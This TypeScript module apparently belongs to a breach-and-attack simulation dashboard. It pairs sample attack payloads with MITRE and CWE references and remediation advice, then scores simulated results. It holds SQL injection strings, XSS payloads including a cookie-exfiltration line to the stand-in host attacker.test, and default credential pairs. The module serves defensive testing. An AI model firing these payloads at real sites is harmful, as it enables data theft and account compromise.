import {
  AdvancedAttackVector,
  ThreatPayloadAudit,
  CyberThreatScorecard,
} from "./types";

interface ThreatTemplate {
  category: ThreatPayloadAudit["category"];
  payload: string;
  targetParameterOrPort: string;
  mitreTactic: string;
  cweReference: string;
  recommendation: string;
}

const SQLI_TEMPLATES: ThreatTemplate[] = [
  {
    category: "SQLI",
    payload: "' OR '1'='1' --",
    targetParameterOrPort: "id / query / filter",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: SQL Injection",
    recommendation: "Use parameterized queries / prepared statements (Prisma / TypeORM) to prevent syntax breakage.",
  },
  {
    category: "SQLI",
    payload: "' UNION SELECT null, username, password FROM users --",
    targetParameterOrPort: "search / accountId",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: SQL Injection",
    recommendation: "Deploy WAF rule SQLi-942100 (OWASP CRS) to inspect and block UNION SELECT statements.",
  },
  {
    category: "SQLI",
    payload: "1; WAITFOR DELAY '0:0:5'--",
    targetParameterOrPort: "sort / order_by",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: Blind Time-Based SQLi",
    recommendation: "Strictly whitelist allowed sort columns and reject unexpected semicolon stacked queries.",
  },
  {
    category: "SQLI",
    payload: "' AND 1=CONVERT(int, (SELECT @@version))--",
    targetParameterOrPort: "category / tag",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-89: Error-Based SQLi",
    recommendation: "Disable verbose upstream database error messages in production responses.",
  },
];

const XSS_TEMPLATES: ThreatTemplate[] = [
  {
    category: "XSS",
    payload: '"><script>alert(document.domain)</script>',
    targetParameterOrPort: "q / redirect / callback",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Reflected XSS",
    recommendation: "Enforce strict HTML entity encoding and Content-Security-Policy: script-src 'self'.",
  },
  {
    category: "XSS",
    payload: '<img src=x onerror="alert(document.cookie)">',
    targetParameterOrPort: "username / profileBio",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Stored XSS",
    recommendation: "Sanitize user HTML inputs with DOMPurify and set HttpOnly flag on all session cookies.",
  },
  {
    category: "XSS",
    payload: 'javascript:/*--></title></style></textarea>*/<svg/onload=alert(1)>',
    targetParameterOrPort: "avatar_url / href",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Polyglot Context Escape XSS",
    recommendation: "Validate URL protocols strictly against ['http:', 'https:'] and reject 'javascript:' schemes.",
  },
  {
    category: "XSS",
    payload: '<svg onload=fetch("//attacker.test/c?"+document.cookie)>',
    targetParameterOrPort: "comment / messageBody",
    mitreTactic: "T1190: Exploit Public-Facing Application",
    cweReference: "CWE-79: Exfiltration DOM XSS",
    recommendation: "Deploy CSP connect-src restrictions to prevent unauthorized outbound exfiltration endpoints.",
  },
];

const BRUTE_FORCE_TEMPLATES: ThreatTemplate[] = [
  {
    category: "BRUTE_FORCE",
    payload: 'admin:admin123 (User-Agent: Hydra/9.5)',
    targetParameterOrPort: "/api/auth/login [POST]",
    mitreTactic: "T1110: Brute Force / Credential Stuffing",
    cweReference: "CWE-307: Improper Restriction of Excessive Auth Attempts",
    recommendation: "Implement exponential backoff rate limiting and automated CAPTCHA triggers on auth routes.",
  },
  {
    category: "BRUTE_FORCE",
    payload: 'root:toor (User-Agent: sqlmap/1.7)',
    targetParameterOrPort: "/api/keys / token",
    mitreTactic: "T1110: Credential Spraying",
    cweReference: "CWE-307: Authentication Bypass",
    recommendation: "Enforce persistent sliding-window IP throttling and block recognized automated scanner signatures.",
  },
  {
    category: "BRUTE_FORCE",
    payload: 'user@corp.internal:Password1! (Rotating User-Agents)',
    targetParameterOrPort: "/api/v1/session",
    mitreTactic: "T1110: Password Spraying",
    cweReference: "CWE-307: Credential Stuffing",
    recommendation: "Mandate Multi-Factor Authentication (TOTP / WebAuthn) for all elevated corporate accounts.",
  },
];

const PORT_RECON_TEMPLATES: ThreatTemplate[] = [
  {
    category: "PORT_RECON",
    payload: "TCP SYN Probe (Port 80/443)",
    targetParameterOrPort: "Edge Ingress Ports 80, 443",
    mitreTactic: "T1046: Network Service Discovery",
    cweReference: "CWE-200: Exposure of Sensitive Information",
    recommendation: "Standard web ingress; ensure HTTP unconditionally redirects to HTTPS with HSTS max-age=31536000.",
  },
  {
    category: "PORT_RECON",
    payload: "TCP SYN Sweep (Port 8080 / 8443 / 3000)",
    targetParameterOrPort: "Alt Management Ports 8080, 8443",
    mitreTactic: "T1046: Network Service Discovery",
    cweReference: "CWE-284: Improper Access Control",
    recommendation: "Restrict internal development and administrative ports via security group / perimeter firewall rules.",
  },
  {
    category: "PORT_RECON",
    payload: "Database Reconnaissance (Port 5432 / 6379 / 27017)",
    targetParameterOrPort: "Postgres / Redis / Mongo Ports",
    mitreTactic: "T1046: Network Service Discovery",
    cweReference: "CWE-200: Exposure of Data Infrastructure",
    recommendation: "Bind database listeners strictly to 127.0.0.1 or VPC private subnet interfaces; zero public IP binding.",
  },
];

export function getThreatTemplatesForVector(vector: AdvancedAttackVector): ThreatTemplate[] {
  switch (vector) {
    case "SQLI_INJECTION_FLOOD":
      return SQLI_TEMPLATES;
    case "XSS_POLYGLOT_STORM":
      return XSS_TEMPLATES;
    case "BRUTE_FORCE_CREDENTIAL_STUFFING":
      return BRUTE_FORCE_TEMPLATES;
    case "PORT_SCAN_RECON_FLOOD":
      return PORT_RECON_TEMPLATES;
    default:
      // Mixed BAS baseline
      return [
        SQLI_TEMPLATES[0],
        SQLI_TEMPLATES[1],
        XSS_TEMPLATES[0],
        XSS_TEMPLATES[1],
        BRUTE_FORCE_TEMPLATES[0],
        PORT_RECON_TEMPLATES[1],
      ];
  }
}

export function buildThreatPayloadAudits(
  vector: AdvancedAttackVector,
  rateLimitEnforced: boolean,
  wafMitigated403: number
): ThreatPayloadAudit[] {
  const templates = getThreatTemplatesForVector(vector);

  return templates.map((tmpl, idx) => {
    const isWafActive = wafMitigated403 > 0;
    const isBlocked = isWafActive || rateLimitEnforced || idx === 0;

    let httpStatus: number;
    let threatVerdict: ThreatPayloadAudit["threatVerdict"];

    if (!isBlocked) {
      httpStatus = 200;
      threatVerdict = "POTENTIAL_EXPLOIT_LEAK";
    } else if (rateLimitEnforced && idx % 2 === 1) {
      httpStatus = 429;
      threatVerdict = "RATE_LIMITED_429";
    } else {
      httpStatus = 403;
      threatVerdict = "BLOCKED_BY_WAF";
    }

    const latencyMs = isBlocked ? 18 + idx * 4 : 45 + idx * 8;

    return {
      id: `threat_${idx + 1}_${tmpl.category.toLowerCase()}`,
      category: tmpl.category,
      payload: tmpl.payload,
      targetParameterOrPort: tmpl.targetParameterOrPort,
      mitreTactic: tmpl.mitreTactic,
      blocked: isBlocked,
      httpStatus,
      latencyMs,
      threatVerdict,
      cweReference: tmpl.cweReference,
      recommendation: tmpl.recommendation,
    };
  });
}

export function calculateThreatScorecard(audits: ThreatPayloadAudit[]): CyberThreatScorecard {
  const total = Math.max(1, audits.length);
  const blockedCount = audits.filter((a) => a.blocked).length;
  const bypassedCount = total - blockedCount;
  const deflectionRatePct = Math.round((blockedCount / total) * 1000) / 10;

  let securityPostureGrade: CyberThreatScorecard["securityPostureGrade"] = "HIGHLY_VULNERABLE";
  if (deflectionRatePct >= 90) {
    securityPostureGrade = "SECURE_HARDENED";
  } else if (deflectionRatePct >= 70) {
    securityPostureGrade = "ADEQUATE";
  } else if (deflectionRatePct >= 40) {
    securityPostureGrade = "PERIMETER_AT_RISK";
  }

  const mitreTactics = [
    { tacticId: "T1190", name: "Exploit Public-Facing Application" },
    { tacticId: "T1110", name: "Brute Force & Credential Stuffing" },
    { tacticId: "T1046", name: "Network Service Discovery" },
    { tacticId: "T1498", name: "Network Denial of Service" },
  ];

  const mitreCoverage = mitreTactics.map((t) => {
    const matchingAudits = audits.filter((a) => a.mitreTactic.startsWith(t.tacticId));
    if (matchingAudits.length === 0) {
      return { tacticId: t.tacticId, name: t.name, status: "PROTECTED" as const };
    }
    const allBlocked = matchingAudits.every((a) => a.blocked);
    const anyBlocked = matchingAudits.some((a) => a.blocked);

    let status: "PROTECTED" | "PARTIALLY_SHIELDED" | "EXPOSED" = "EXPOSED";
    if (allBlocked) status = "PROTECTED";
    else if (anyBlocked) status = "PARTIALLY_SHIELDED";

    return { tacticId: t.tacticId, name: t.name, status };
  });

  const criticalThreatAlerts: string[] = [];
  const bypassedSql = audits.find((a) => !a.blocked && a.category === "SQLI");
  const bypassedXss = audits.find((a) => !a.blocked && a.category === "XSS");
  const bypassedAuth = audits.find((a) => !a.blocked && a.category === "BRUTE_FORCE");
  const bypassedPort = audits.find((a) => !a.blocked && a.category === "PORT_RECON");

  if (bypassedSql) {
    criticalThreatAlerts.push("Active SQL Injection vulnerability detected: Upstream database failed to filter stacked quotes.");
  }
  if (bypassedXss) {
    criticalThreatAlerts.push("XSS payload reflected without sanitization: Content-Security-Policy header is missing or unenforced.");
  }
  if (bypassedAuth) {
    criticalThreatAlerts.push("Authentication route lacks progressive rate limiting: Susceptible to automated credential stuffing.");
  }
  if (bypassedPort) {
    criticalThreatAlerts.push("Administrative service port exposed to public ingress: Restrict access via perimeter security groups.");
  }

  return {
    totalAttacksSimulated: total,
    blockedCount,
    bypassedCount,
    deflectionRatePct,
    securityPostureGrade,
    mitreCoverage,
    criticalThreatAlerts,
  };
}
